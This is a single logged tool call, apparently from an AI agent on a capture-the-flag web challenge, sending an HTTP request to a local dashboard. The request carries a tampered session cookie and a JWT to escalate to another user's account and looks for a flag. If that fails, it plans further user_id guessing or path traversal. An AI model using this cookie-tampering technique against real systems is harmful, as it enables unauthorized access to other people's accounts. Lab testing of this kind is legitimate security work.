# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 篡改session cookie中user_id尝试越权访问dashboard

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若无效则尝试其他user_id值或路径遍历","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: auth_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6InRlc3QiLCJ1c2VyX2lkIjoxMDAzMiwidXNlcl90eXBlIjoiY3VzdG9tZXIifQ.ubKxvL3U9FouYhgqbsNNfV7C6iaVCJ83foZ1bq8roEs; session=eyJ1c2VyX2lkIjoxMDAzMX0.ahf2yA.EZlmhpFJjws8Ub9CZlaF9sbmxIs","keyword":"flag","method":"GET","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32791/dashboard"},"human_readable_thought":"篡改session cookie中user_id尝试越权访问dashboard","identifier":"session_cookie_user_id_tamper","next_movements":[{"id":"session_cookie_tamper","op":"doing"}]}
```

